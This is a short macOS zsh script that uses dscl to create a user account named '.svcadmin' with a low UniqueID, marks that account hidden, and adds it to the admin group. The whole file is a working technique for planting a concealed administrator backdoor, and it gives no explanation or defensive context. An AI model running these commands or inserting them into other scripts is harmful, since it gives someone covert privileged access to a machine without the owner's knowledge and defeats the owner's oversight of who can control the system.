#!/bin/zsh
dscl . -create /Users/.svcadmin
dscl . -create /Users/.svcadmin UniqueID 499
dscl . -create /Users/.svcadmin IsHidden 1
dseditgroup -o edit -a .svcadmin -t user admin
